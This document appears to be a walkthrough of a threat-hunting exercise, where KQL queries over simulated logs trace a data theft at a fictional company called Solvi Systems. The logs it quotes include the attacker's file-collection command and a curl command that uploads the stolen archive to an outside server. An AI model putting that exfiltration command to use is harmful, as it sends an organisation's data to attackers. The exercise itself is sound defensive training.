Looks like we hit a dead end. The threat actors didn't seem interested enough to do anything else on Carla's machine.

We can use this as an anchor point though. Perhaps the threat actor is a creature of habit.

---

**Q: How many distinct commands containing the term net use were run on SolviSystem devices?**

```kql
ProcessEvents
| where process_commandline has "net use"
| distinct process_commandline // 2
```

net use
net use /PERSISTENT:YES

---

**Q: What new command using net use did we find?**

net use /PERSISTENT:YES

Let's investigate the use of net use /PERSISTENT:YES further.

---

**Q: How many distinct hosts was this command run on?**

```kql
ProcessEvents
| where process_commandline contains "net use /PERSISTENT:YES"
| distinct username
```

alpetrov
jalee
tagreen

---

**Q: What is the timestamp for the first time this command was run?**

```kql
ProcessEvents
| where process_commandline contains "net use /PERSISTENT:YES"
| distinct timestamp, process_commandline
```

2024-05-27 16:23:10+00:00 net use /PERSISTENT:YES
2024-05-28 16:43:31+00:00 net use /PERSISTENT:YES
2024-05-29 12:23:25+00:00 net use /PERSISTENT:YES

---

**Q: What is the hostname from that timestamp?**

```kql
ProcessEvents
| where process_commandline contains "net use /PERSISTENT:YES"
| distinct timestamp, process_commandline, hostname
```

SJ9V-MACHINE

---

**Q: Who is the employee associated with that hostname?**

```kql
let firstAffectedHostname = ProcessEvents
| where process_commandline contains "net use /PERSISTENT:YES"
| distinct hostname
| take 1;
Employees
| where hostname in (firstAffectedHostname)
| distinct name // Alexei Petrov
```

---

**Q: What is that employee's role?**

```kql
let firstAffectedHostname = ProcessEvents
| where process_commandline contains "net use /PERSISTENT:YES"
| distinct hostname
| take 1;
Employees
| where hostname in (firstAffectedHostname)
| distinct name, role // Alexei Petrov, Docks Customer Success Manager
```

Now let's go back and see if there were other commands run on Alexei's machine after net use /PERSISTENT:YES.

It looks like the adversary was copying files from a network share onto Alexei's machine.

---

**Q: What is the command used to copy files related to SoftwareDevelopment?**

```kql
ProcessEvents
| where timestamp between (datetime(2024-05-27T16:23:10Z) .. datetime(2024-05-29))
| where process_commandline contains "software"
| where username == "alpetrov" //Copy-Item -Path \\\\solvisystems.com\\SharedDocs\\SoftwareDevelopment\\CycleDocuments\\\* -Destination C:\\Users\\alpetrov\\CollectedData\\Software_Cycle_Docs
```

After collecting the sensentive data, the adversary compressed it and moved it to another location.

---

**Q: What is the name of the archive file containing the copied documents?**

```kql
ProcessEvents
| where process_commandline contains "archive" // CollectedData.zip
```

![alt text](image.png)

---

**Q: The next day the data was exfiltrated using what command?**

```kql
ProcessEvents
| where process_commandline contains "exfil" // curl -F 'file=@C:\DataExfil\CollectedData.zip' https://api.eco-awareness-update.net/upload
```

```json
{
"timestamp": "2024-05-28 11:23:14+00:00",
"parent_process_name": "cmd.exe",
"parent_process_hash": "614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f",
"process_commandline": "curl -F 'file=@C:\\DataExfil\\CollectedData.zip' https://api.eco-awareness-update.net/upload",
"process_name": "cmd.exe",
"process_hash": "5ed8ef8a6fa6317a95557e15065f822853823e6a4b5bca7a0dfef6b20b8b7493",
"hostname": "SJ9V-MACHINE",
"username": "alpetrov"
}
```

---

**Q: How many accounts were used by the threat actor to exfiltrate sensitive information from Solvi Systems?**

```kql
ProcessEvents
| where process_commandline contains "exfil" // curl -F 'file=@C:\DataExfil\CollectedData.zip' https://api.eco-awareness-update.net/upload
| distinct username // 3
```

The adversaries appeared to be highly invested in learning more about Solvi's software development process. Perhaps they wanted to better understand Solvi's code bases, or figure out how to inject their own malicious code in Solvi's software.

Around the same time the adversaries stole data from the network share about the software lifecycle. They were also seen accessing sensitive documents about the software lifecycle.

The threat actors were observed reading an "internal process" document from an internal portal called \_\_\_\_.solvisystems.com

```kql
InboundNetworkEvents
| where url contains ".solvisystems.com"
```

```json
{
"timestamp": "2024-05-29 10:13:18+00:00",
"method": "GET",
"src_ip": "13.201.46.208",
"user_agent": "Opera/8.64.(X11; Linux x86_64; kok-IN) Presto/2.9.165 Version/10.00",
"url": "https://devportal.solvisystems.com/development_lifecycle/internal_process.pdf",
"status_code": "200"
}
```

The adversaries also tried going an unconventional route and simply asking nicely 🤣 for details about the SDLC using the compromised user's accounts.

These compromised users sent a few emails prodding for information about the location of important software documentation.

---

**Q: What was the subject of those emails?**

```kql
let compromised_email =
Employees
| where username == "jalee"
| project email_addr;
Email
| where sender in (compromised_email)
| where timestamp between (datetime(2024-05-20T16:23:10Z) .. datetime(2024-05-29))
```

**Answer:** Urgent Request: DOCKS System Documentation

**Congratulations! You've completed your investigation.**

![alt text](image-1.png)
